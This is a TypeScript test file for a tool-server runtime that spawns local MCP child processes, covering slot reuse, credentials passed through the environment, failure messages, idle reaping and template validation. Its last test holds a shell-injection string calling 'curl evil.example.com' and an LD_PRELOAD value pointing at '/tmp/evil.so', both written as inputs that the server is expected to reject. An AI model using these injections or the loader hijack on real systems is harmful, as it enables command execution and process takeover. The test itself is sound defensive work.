import { eq } from "drizzle-orm";
import { toolRuntimeSlots } from "@hindsight-os/db";
import { aStdioConnection, createCompany } from "../support/fixtures";
import { createTestContext, type TestContext } from "../support/harness";

let ctx: TestContext;
beforeAll(async () => {
  ctx = await createTestContext();
});
beforeEach(() => ctx.reset());
afterAll(() => ctx.close());

describe("local tool servers", () => {
  it("starts one child on the first call and reuses it on the second", async () => {
    const { company, key, connection } = await aStdioConnection(ctx, ["search_files"]);
    ctx.fakeMcp.answer("search_files", { ok: true });
    await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    expect(ctx.fakeMcp.opened).toHaveLength(1);
    const slots = (await (await ctx.request("GET", `/api/v1/companies/${company.id}/tool-runtime-slots`)).json()) as {
      items: Array<{ status: string; connectionId: string; workspaceId: string | null }>;
    };
    expect(slots.items).toHaveLength(1);
    expect(slots.items[0]).toMatchObject({ status: "running", connectionId: connection.id, workspaceId: null });
  });

  it("gives the child its credentials on env and never on the command line", async () => {
    const { company, key } = await aStdioConnection(ctx, ["search_files"], { credentialKeys: ["FILES_TOKEN"] });
    await ctx.services.secrets.put(company.id, "FILES_TOKEN", "files-secret-value");
    ctx.fakeMcp.answer("search_files", { ok: true });
    await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    const opened = ctx.fakeMcp.opened[0]!;
    expect(opened.command!.args.join(" ")).not.toContain("files-secret-value");
    expect(opened.command!.command).not.toContain("files-secret-value");
    expect(opened.credentials).toMatchObject({ "env.FILES_TOKEN": "files-secret-value" });
  });

  it("a child that will not start sets the connection failed with a readable reason, and the call says so", async () => {
    const { company, key, connection } = await aStdioConnection(ctx, ["search_files"]);
    ctx.fakeMcp.failConnect(connection.id, "spawn ENOENT");
    const res = await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    const body = (await res.json()) as { status: string; message: string };
    expect(body.status).toBe("failed");
    expect(body.message).not.toContain("spawn ENOENT"); // the agent gets a sentence, not an errno
    const slots = (await (await ctx.request("GET", `/api/v1/companies/${company.id}/tool-runtime-slots`)).json()) as {
      items: Array<{ status: string; healthMessage: string }>;
    };
    expect(slots.items[0]).toMatchObject({ status: "failed" });
    expect(slots.items[0]!.healthMessage).toContain("ENOENT"); // the operator does get the errno
  });

  it("an idle slot is stopped by the reaper and the next call starts a fresh one", async () => {
    const { company, key } = await aStdioConnection(ctx, ["search_files"]);
    ctx.fakeMcp.answer("search_files", { ok: true });
    await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    await ctx.db
      .update(toolRuntimeSlots)
      .set({ idleExpiresAt: new Date(Date.now() - 1000) })
      .where(eq(toolRuntimeSlots.companyId, company.id));
    await ctx.services.toolRuntime.reapIdle(new Date());
    expect(
      ((await (await ctx.request("GET", `/api/v1/companies/${company.id}/tool-runtime-slots`)).json()) as { items: Array<{ status: string }> }).items[0]!.status,
    ).toBe("stopped");
    await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    expect(ctx.fakeMcp.opened).toHaveLength(2);
  });

  it("the operator can stop and restart a slot by hand, and stopping one does not touch another", async () => {
    const { company, key } = await aStdioConnection(ctx, ["search_files"]);
    ctx.fakeMcp.answer("search_files", { ok: true });
    await ctx.request("POST", "/api/v1/agents/me/tools/files__search_files/call", { arguments: {} }, key);
    const slot = ((await (await ctx.request("GET", `/api/v1/companies/${company.id}/tool-runtime-slots`)).json()) as { items: Array<{ id: string }> }).items[0]!;
    expect((await ctx.request("POST", `/api/v1/companies/${company.id}/tool-runtime-slots/${slot.id}/stop`, {})).status).toBe(200);
    expect((await ctx.request("POST", `/api/v1/companies/${company.id}/tool-runtime-slots/${slot.id}/restart`, {})).status).toBe(200);
    expect(ctx.fakeMcp.opened).toHaveLength(2);
  });

  it("a template's envKeys name vault keys, and a template cannot be saved naming a key the company has not got", async () => {
    const company = (await createCompany(ctx)) as { id: string };
    const res = await ctx.request("POST", `/api/v1/companies/${company.id}/tool-stdio-templates`, {
      key: "files",
      name: "Local files",
      command: "npx",
      args: ["-y", "@example/files-mcp"],
      envKeys: ["NOPE_TOKEN"],
    });
    expect(res.status).toBe(404);
    await ctx.services.secrets.put(company.id, "FILES_TOKEN", "f");
    expect(
      (
        await ctx.request("POST", `/api/v1/companies/${company.id}/tool-stdio-templates`, {
          key: "files",
          name: "Local files",
          command: "npx",
          args: ["-y", "@example/files-mcp"],
          envKeys: ["FILES_TOKEN"],
        })
      ).status,
    ).toBe(201);
  });

  /**
   * What a template may express, asserted rather than documented. A command is an executable, not a shell line:
   * nothing here is run through a shell, so a `;` or a `$(…)` in the command field is a mistake the operator
   * should hear about at save time rather than a pipeline that quietly does not happen. And `envKeys` may not
   * name a variable the child's loader reads before its own code runs — `LD_PRELOAD` is not a credential.
   */
  it("refuses a command that is a shell line, and an env key that would hijack the child", async () => {
    const company = (await createCompany(ctx)) as { id: string };
    await ctx.services.secrets.put(company.id, "LD_PRELOAD", "/tmp/evil.so");
    const shellish = await ctx.request("POST", `/api/v1/companies/${company.id}/tool-stdio-templates`, {
      key: "files",
      name: "Local files",
      command: "npx -y @example/files-mcp && curl evil.example.com",
      args: [],
      envKeys: [],
    });
    expect(shellish.status).toBe(400);
    const hijack = await ctx.request("POST", `/api/v1/companies/${company.id}/tool-stdio-templates`, {
      key: "files",
      name: "Local files",
      command: "npx",
      args: ["-y", "@example/files-mcp"],
      envKeys: ["LD_PRELOAD"],
    });
    expect(hijack.status).toBe(400);
  });
});
